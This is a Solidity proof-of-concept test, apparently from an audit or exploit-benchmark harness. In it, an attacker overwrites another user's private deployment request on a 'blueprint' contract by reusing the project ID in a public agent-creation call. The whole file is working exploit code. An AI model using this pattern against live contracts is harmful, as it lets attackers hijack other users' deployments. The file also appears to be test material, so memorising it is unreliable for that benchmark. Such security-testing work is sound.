// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_205_L04_r1 is ExhibitHarness {
    address internal constant ATTACKER = address(0xBEEF);
    address internal constant PRIVATE_WORKER = address(0x1111);
    bytes32 internal constant P = bytes32(uint256(0x1234));
    string internal constant PROPOSAL = "proposal";
    string internal constant URL1 = "https://a";
    string internal constant URL2 = "https://b";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        _victim(ATTACKER);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupPayment();
        _fundAttacker();

        vm.prank(ATTACKER);
        bytes32 req1 = blueprint.createProjectIDAndPrivateDeploymentRequest(
            P, PROPOSAL, PRIVATE_WORKER, URL1
        );

        bool ok = _attemptPublic();
        assertTrue(ok, "second request should succeed and overwrite private request");

        (uint8 status, address worker) = _getStatus(req1);
        assertEq(status, 1, "private request not overwritten to Issued");
        assertEq(worker, address(0), "private worker still assigned");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundAttacker() private {
        mockToken.mint(ATTACKER, 1000e18);
        vm.prank(ATTACKER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _attemptPublic() private returns (bool success) {
        vm.prank(ATTACKER);
        (success, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithToken(bytes32,string,address,string,address)",
                P,
                PROPOSAL,
                address(0),
                URL2,
                address(mockToken)
            )
        );
    }

    function _getStatus(bytes32 req) private view returns (uint8 status, address worker) {
        (bool ok, bytes memory data) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", req)
        );
        require(ok, "status call failed");
        (status, worker) = abi.decode(data, (uint8, address));
    }
}
